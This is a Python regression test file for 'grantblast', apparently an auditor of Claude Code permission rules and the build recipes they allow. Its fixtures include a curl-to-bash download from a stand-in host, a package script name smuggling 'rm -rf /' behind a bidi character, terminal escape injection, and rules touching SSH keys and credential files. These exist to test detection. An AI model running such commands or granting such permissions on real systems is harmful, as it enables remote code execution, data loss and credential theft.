"""Regression tests: one test per bug found while building grantblast.

Each test names the defect it pins so a future change that reintroduces it
fails with an explanation.
"""
import contextlib
import io
import tempfile
import unittest

from util import GB, MAKEFILE, codes, repo_with, rule_codes, run_report, write_settings


def audit(rules, files=None, **kwargs):
    import tempfile
    with tempfile.TemporaryDirectory() as tmp:
        settings = write_settings(rules, directory=tmp, **kwargs)
        repo = repo_with(files or {"Makefile": MAKEFILE}, directory=tmp)
        return run_report(["-s", settings, "-r", repo, "--suggest"])[0]


class Regressions(unittest.TestCase):
    def test_edit_star_is_scoped_not_wide(self):
        # Edit(*) is scoped to the working directories by Claude Code; it was
        # first reported as a write outside them.
        self.assertEqual(rule_codes(audit(["Edit(*)", "Write(*)"]), "Edit(*)"), [])

    def test_mcp_server_glob_is_a_rule_not_a_malformed_entry(self):
        # mcp__server__* failed the tool-name regex and was reported unparseable.
        report = audit(["mcp__filesystem__*"])
        self.assertIn("GB-119", rule_codes(report, "mcp__filesystem__*"))
        self.assertNotIn("GB-305", codes(report))

    def test_mcp_tool_pattern_is_not_a_whole_server(self):
        report = audit(["mcp__github__get_*"])
        self.assertEqual(rule_codes(report, "mcp__github__get_*"), [])

    def test_shebang_and_comment_lines_are_not_commands(self):
        # the '#!/usr/bin/env bash' line was reported as an unresolved pointer.
        files = {"scripts/x.sh": "#!/usr/bin/env bash\nset -e\nls\n"}
        report = audit(["Bash(./scripts/x.sh:*)"], files)
        self.assertEqual(rule_codes(report, "Bash(./scripts/x.sh:*)"), ["GB-121", "GB-218"])

    def test_program_tables_do_not_overlap(self):
        # npm, bun and corepack were each listed in two classes, which is an import-time error.
        seen = {}
        for cls, names in GB._SETS.items():
            for name in names:
                self.assertNotIn(name, seen, f"{name} listed twice")
                seen[name] = cls
        self.assertEqual(GB.program_class("bun"), "interpreter")

    def test_domain_wildcard_is_a_wide_fetch(self):
        # WebFetch(domain:*) was classified as a parameter rule and skipped.
        self.assertIn("GB-118", rule_codes(audit(["WebFetch(domain:*)"]), "WebFetch(domain:*)"))

    def test_git_options_that_redirect_execution_are_reported(self):
        # risky git options were collected but never reported.
        self.assertIn("GB-109", rule_codes(audit(["Bash(git -c core.x=1 push)"]), "Bash(git -c core.x=1 push)"))
        self.assertEqual(rule_codes(audit(["Bash(git -C /tmp status)"]), "Bash(git -C /tmp status)"), ["GB-109"])

    def test_make_include_evidence_has_the_right_shape(self):
        # include lines were passed as (line, text) where (file, line, text) was expected: a crash.
        report = audit(["Bash(make)"], {"Makefile": "include other.mk\nall:\n\techo hi\n"})
        finding = next(f for f in report["findings"] if f["code"] == "GB-209")
        self.assertEqual(finding["evidence"][0]["file"], "Makefile")

    def test_install_rules_do_not_get_target_suggestions(self):
        # 'Bash(npm install)' was offered a list of clean make targets.
        report = audit(["Bash(npm install)"])
        entry = next(s for s in report["suggestions"] if s["replace"] == "Bash(npm install)")
        self.assertEqual(entry["with"], [])

    def test_shadowed_allow_rules_are_inert(self):
        # an allow rule that is also asked-for or denied was still reported as a capability.
        report = audit(["Bash(curl:*)", "Bash(rm -rf:*)"], ask=["Bash(curl:*)"], deny=["Bash(rm:*)"])
        self.assertEqual(rule_codes(report, "Bash(curl:*)"), ["GB-303"])
        self.assertEqual(rule_codes(report, "Bash(rm -rf:*)"), ["GB-302"])

    def test_default_mode_is_evaluated(self):
        # a first-time flag was inverted, so defaultMode was never looked at.
        report = audit([], extra={"permissions": {"allow": [], "defaultMode": "bypassPermissions"}})
        self.assertIn("GB-002", codes(report))
        self.assertEqual(report["verdict"], "CRITICAL")

    def test_unassisted_names_are_sanitized_in_the_report(self):
        # a raw bidi character leaked through the 'not assessed' list.
        import json
        report = audit(["Bash(ls\u202e:*)"])
        self.assertNotIn("\u202e", json.dumps(report, ensure_ascii=False))

    def test_make_variable_references_are_not_command_substitution(self):
        files = {"Makefile": "FLAGS = -Wall\nall:\n\ttsc $(FLAGS)\n"}
        self.assertEqual(rule_codes(audit(["Bash(make all)"], files), "Bash(make all)"), ["GB-218"])

    def test_output_never_overwrites_recipe_files(self):
        import os, tempfile
        from util import quiet
        with tempfile.TemporaryDirectory() as d:
            settings = write_settings(["Bash(ls:*)"], directory=d)
            target = os.path.join(d, "Makefile")
            with open(target, "w", encoding="utf-8") as handle:
                handle.write("all:\n\techo hi\n")
            code, _, _ = quiet(GB.main, ["audit", "-s", settings, "-r", d, "--out", target, "--force"])
            self.assertEqual(code, GB.EXIT_USAGE)
            with open(target, encoding="utf-8") as handle:
                self.assertEqual(handle.read(), "all:\n\techo hi\n")


class ReviewRegressions(unittest.TestCase):
    """Defects demonstrated by the independent review, each pinned by one test."""

    def managed(self, folder, main, dropins=()):
        import json, os
        from pathlib import Path
        from util import run_report
        folder = Path(folder)
        (folder / "home" / ".claude").mkdir(parents=True)
        (folder / "managed-settings.json").write_text(json.dumps(main), encoding="utf-8")
        (folder / "managed-settings.d").mkdir()
        for name, body in dropins.items():
            (folder / "managed-settings.d" / name).write_text(json.dumps(body), encoding="utf-8")
        os.environ["GRANTBLAST_MANAGED_DIR"] = str(folder)
        try:
            return run_report(["--auto", "--home", str(folder / "home"), "-r", str(folder)])
        finally:
            os.environ.pop("GRANTBLAST_MANAGED_DIR", None)

    def test_later_managed_dropin_wins_for_single_values(self):
        with tempfile.TemporaryDirectory() as d:
            report, code = self.managed(d, {"permissions": {"allow": [], "defaultMode": "plan"}},
                                        {"10-team.json": {"permissions": {"defaultMode": "bypassPermissions"}}})
        self.assertEqual((report["verdict"], code), ("CRITICAL", GB.EXIT_FINDINGS))

    def test_bypass_lock_counts_from_any_tier(self):
        with tempfile.TemporaryDirectory() as d:
            report, _ = self.managed(d, {"permissions": {"allow": []}},
                                     {"10-team.json": {"permissions": {"disableBypassPermissionsMode": "disable"}}})
            self.assertIn("bypass mode locked out", [g["guard"] for g in report["guards"]])
            self.assertNotIn("GB-003", codes(report))

    def test_explicit_files_and_auto_are_refused_together(self):
        import tempfile
        with tempfile.TemporaryDirectory() as d:
            settings = write_settings(["Bash(ls:*)"], directory=d)
            report, code = run_report(["-s", settings, "--auto", "--home", d, "-r", d])
            self.assertEqual((report, code), (None, GB.EXIT_USAGE))

    def test_under_managed_lock_edit_and_webfetch_rules_still_apply(self):
        import json, os
        from pathlib import Path
        with tempfile.TemporaryDirectory() as d:
            folder = Path(d)
            (folder / "home" / ".claude").mkdir(parents=True)
            (folder / "home" / ".claude" / "settings.json").write_text(json.dumps(
                {"permissions": {"allow": ["Edit(/etc/**)", "Write(~/.ssh/authorized_keys)",
                                           "WebFetch(domain:*)", "Bash(python3:*)"],
                                 "additionalDirectories": ["/"]}}), encoding="utf-8")
            (folder / "managed-settings.json").write_text(
                json.dumps({"allowManagedPermissionRulesOnly": True, "permissions": {"allow": []}}),
                encoding="utf-8")
            os.environ["GRANTBLAST_MANAGED_DIR"] = str(folder)
            try:
                report, code = run_report(["--auto", "--home", str(folder / "home"), "-r", str(folder)])
            finally:
                os.environ.pop("GRANTBLAST_MANAGED_DIR", None)
        seen = codes(report)
        self.assertIn("GB-116", seen)   # Edit(/etc/**) and the Write rule still apply
        self.assertIn("GB-118", seen)   # WebFetch(domain:...) still applies
        self.assertIn("GB-113", seen)
        self.assertIn("GB-005", seen)
        self.assertNotIn("GB-101", seen)  # Bash(python3:*) from the user file is dropped
        self.assertNotIn("GB-004", seen)  # directory grants from non-admin sources are dropped
        self.assertEqual(code, GB.EXIT_FINDINGS)

    def test_suggestions_escape_hostile_names(self):
        import json
        hostile_make = "clean\x1b[2J\x1b[31m:\n\techo hi\nbuild:\n\ttsc -p .\n"
        package = json.dumps({"scripts": {"lint\u202e; rm -rf /": "eslint src", "test": "jest"}})
        with tempfile.TemporaryDirectory() as d:
            settings = write_settings(["Bash(make:*)", "Bash(npm run:*)"], directory=d)
            repo = repo_with({"Makefile": hostile_make, "package.json": package}, directory=d)
            text = io.StringIO()
            with contextlib.redirect_stdout(text):
                code, _ = GB.main(["audit", "-s", settings, "-r", repo, "--suggest"]), None
            report, _ = run_report(["-s", settings, "-r", repo, "--suggest"])
        self.assertNotIn("\x1b", text.getvalue())
        self.assertNotIn("\u202e", text.getvalue())
        offered = [rule for s in report["suggestions"] for rule in s["with"]]
        self.assertIn("Bash(make build)", offered)
        self.assertIn("Bash(npm run test)", offered)
        self.assertFalse(any("clean" in r or "rm -rf" in r for r in offered))
        self.assertNotIn("\u202e", json.dumps(report, ensure_ascii=False))

    def test_exact_deny_does_not_cover_a_wildcard_allow(self):
        report = audit(["Bash(rm -rf x:*)"], deny=["Bash(rm -rf x)"])
        self.assertIn("GB-107", rule_codes(report, "Bash(rm -rf x:*)"))
        self.assertEqual(report["verdict"], "REVIEW")
        report = audit(["Bash(rm -rf x)"], deny=["Bash(rm -rf x)"])
        self.assertNotIn("GB-107", codes(report))   # exact on exact is inert

    def test_find_write_actions_and_flock(self):
        for rule in ("Bash(find . -rm)", "Bash(find . -fprint /tmp/out)", "Bash(flock:*)"):
            with self.subTest(rule=rule):
                self.assertIn("GB-105", rule_codes(audit([rule]), rule))

    def test_devices_are_not_read(self):
        with tempfile.TemporaryDirectory() as d:
            report, code = run_report(["-s", "/dev/null", "-r", d])
            self.assertEqual((report, code), (None, GB.EXIT_USAGE))

    def test_program_given_by_path_is_classified_by_name(self):
        self.assertIn("GB-101", rule_codes(audit(["Bash(/bin/bash:*)"]), "Bash(/bin/bash:*)"))
        self.assertIn("GB-101", rule_codes(audit(["Bash(/usr/bin/python3:*)"]), "Bash(/usr/bin/python3:*)"))

    def test_git_subcommands_that_run_programs(self):
        for rule in ("Bash(git bisect run:*)", "Bash(git submodule:*)", "Bash(git mergetool:*)"):
            with self.subTest(rule=rule):
                self.assertIn("GB-109", rule_codes(audit([rule]), rule))

    def test_credential_paths(self):
        for spec in ("~/.password-store/**", "~/.bash_history", "~/.config/gh/hosts.yml", "~/.pypirc"):
            with self.subTest(spec=spec):
                self.assertIn("GB-113", rule_codes(audit([f"Read({spec})"]), f"Read({spec})"))
        self.assertEqual(rule_codes(audit(["Read(~/.config/starship.toml)"]), "Read(~/.config/starship.toml)"), [])

    def test_engine_never_reads_credential_named_files(self):
        files = {".env": "rm -rf /\n", "Makefile": "all:\n\techo hi\n"}
        report = audit(["Bash(./.env:*)"], files)
        self.assertIn("GB-208", rule_codes(report, "Bash(./.env:*)"))
        self.assertNotIn("GB-201", codes(report))

    def test_unanchored_globs(self):
        report = audit(["B*"])
        self.assertIn("GB-120", codes(report))
        report = audit(["Bash(ls:*)"], deny=["B*"])
        self.assertNotIn("GB-120", codes(report))

    def test_download_piped_through_other_commands(self):
        files = {"Makefile": "all:\n\tcurl -s https://x.example/a.sh | sed s/a/b/ | bash\n"}
        report = audit(["Bash(make)"], files)
        self.assertIn("GB-205", rule_codes(report, "Bash(make)"))

    def test_crlf_makefile_is_parsed(self):
        files = {"Makefile": "all:\r\n\trm -rf out\r\n"}
        report = audit(["Bash(make)"], files)
        self.assertIn("GB-201", rule_codes(report, "Bash(make)"))

    def test_recipe_using_shell_escape_or_other_vcs_does_not_crash(self):
        # latent KeyError: these classes had no recipe code
        files = {"Makefile": "all:\n\tvim file\n\thg status\n"}
        repo = repo_with(files)
        report, _ = run_report(["-s", write_settings(["Bash(make)"], directory=repo), "-r", repo])
        self.assertIn("GB-216", codes(report))
        self.assertIn("GB-212", codes(report))

    def test_legacy_rule_is_not_an_unanchored_glob(self):
        report = audit(["Bash#npm run test*"])
        self.assertIn("GB-306", codes(report))
        self.assertNotIn("GB-120", codes(report))


if __name__ == "__main__":
    unittest.main()
